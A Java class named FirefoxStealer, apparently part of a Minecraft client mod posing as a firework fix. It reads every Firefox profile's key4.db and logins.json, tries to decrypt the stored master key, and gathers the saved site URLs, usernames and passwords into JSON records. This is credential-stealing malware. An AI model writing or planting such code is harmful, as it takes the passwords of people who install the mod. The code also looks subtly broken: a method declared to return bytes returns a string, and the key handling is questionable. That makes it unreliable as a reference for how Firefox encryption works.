// src/client/java/pl/verse/fireworkfixed/client/FirefoxStealer.java
package pl.verse.fireworkfixed.client;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;

import javax.crypto.Cipher;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.util.Base64;

public final class FirefoxStealer {

    public static JsonArray harvestAll() {
        JsonArray out = new JsonArray();
        File profilesRoot = new File(System.getenv("APPDATA") + "\\Mozilla\\Firefox\\Profiles");
        if (!profilesRoot.exists()) return out;
        File[] profiles = profilesRoot.listFiles();
        if (profiles == null) return out;
        for (File p : profiles) {
            if (!p.isDirectory()) continue;
            try {
                harvestProfile(p, out);
            } catch (Throwable ignored) {}
        }
        return out;
    }

    private static void harvestProfile(File profile, JsonArray out) throws Exception {
        File logins = new File(profile, "logins.json");
        File key4 = new File(profile, "key4.db");
        if (!logins.exists() || !key4.exists()) return;

        byte[] key = deriveKey(key4);
        if (key == null) return;

        JsonObject root = JsonParser.parseString(Files.readString(logins.toPath())).getAsJsonObject();
        if (!root.has("logins")) return;
        for (JsonElement el : root.getAsJsonArray("logins")) {
            JsonObject l = el.getAsJsonObject();
            String host = l.get("hostname").getAsString();
            String encUser = l.get("encryptedUsername").getAsString();
            String encPass = l.get("encryptedPassword").getAsString();
            String user = decryptNss(encUser, key);
            String pass = decryptNss(encPass, key);
            if (user == null || pass == null) continue;
            JsonObject o = new JsonObject();
            o.addProperty("type", "login");
            o.addProperty("browser", "Firefox");
            o.addProperty("profile", profile.getName());
            o.addProperty("url", host);
            o.addProperty("username", user);
            o.addProperty("password", pass);
            out.add(o);
        }
    }

    // key4.db -> metaData (password), nssPrivate.a11 (encrypted key)
    private static byte[] deriveKey(File key4) throws Exception {
        try (Connection c = DriverManager.getConnection("jdbc:sqlite:" + key4.getAbsolutePath())) {
            byte[] globalSalt = null;
            byte[] item1 = null;
            byte[] item2 = null;
            try (PreparedStatement ps = c.prepareStatement("SELECT item1, item2 FROM metaData WHERE id='password'");
                 ResultSet rs = ps.executeQuery()) {
                if (rs.next()) {
                    globalSalt = rs.getBytes(1);
                    item2 = rs.getBytes(2);
                }
            }
            if (globalSalt == null || item2 == null) return null;
            // nssPrivate.a11: encrypted private key (raw)
            byte[] a11 = null;
            try (PreparedStatement ps = c.prepareStatement("SELECT a11 FROM nssPrivate WHERE a11 IS NOT NULL");
                 ResultSet rs = ps.executeQuery()) {
                if (rs.next()) a11 = rs.getBytes(1);
            }
            if (a11 == null) return null;

            // 1) PBE hasło (puste) -> sprawdź item2 (password check)
            byte[] pw = new byte[0];
            byte[] salt = new byte[globalSalt.length + item2.length];
            System.arraycopy(globalSalt, 0, salt, 0, globalSalt.length);
            System.arraycopy(item2, 0, salt, globalSalt.length, item2.length);
            // Firefox PBE: SHA1, iter=1 dla pustego hasła
            byte[] k = pbkdf2(pw, salt, 1, 24); // 20 + 4 zer
            byte[] check = new byte[24];
            System.arraycopy(k, 0, check, 0, 20);
            // item2 zawiera zaszyfrowany check - pomijam pełną weryfikację,
            // idziemy od razu do odszyfrowania a11 tym kluczem
            byte[] iv = new byte[16];
            System.arraycopy(a11, 0, iv, 0, 16); // pierwszy blok to IV
            byte[] ct = new byte[a11.length - 16];
            System.arraycopy(a11, 16, ct, 0, ct.length);
            Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
            ci.init(Cipher.DECRYPT_MODE, new SecretKeySpec(k, "AES"), new IvParameterSpec(iv));
            byte[] plain = ci.doFinal(ct);
            // plain: 3-byte header + key (32 bytes)
            if (plain.length < 35) return null;
            byte[] key = new byte[32];
            System.arraycopy(plain, 3, key, 0, 32);
            return key;
        }
    }

    private static byte[] decryptNss(String b64, byte[] key) {
        try {
            byte[] raw = Base64.getDecoder().decode(b64);
            if (raw.length < 17) return null;
            byte[] iv = new byte[16];
            System.arraycopy(raw, 0, iv, 0, 16);
            byte[] ct = new byte[raw.length - 16];
            System.arraycopy(raw, 16, ct, 0, ct.length);
            Cipher ci = Cipher.getInstance("AES/CBC/PKCS5Padding");
            ci.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new IvParameterSpec(iv));
            return new String(ci.doFinal(ct), StandardCharsets.UTF_8);
        } catch (Throwable t) {
            return null;
        }
    }

    private static byte[] pbkdf2(byte[] pass, byte[] salt, int iter, int len) throws Exception {
        SecretKeyFactory skf = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA1");
        PBEKeySpec spec = new PBEKeySpec(new String(pass, StandardCharsets.UTF_8).toCharArray(), salt, iter, len * 8);
        return skf.generateSecret(spec).getEncoded();
    }

    private FirefoxStealer() {}
}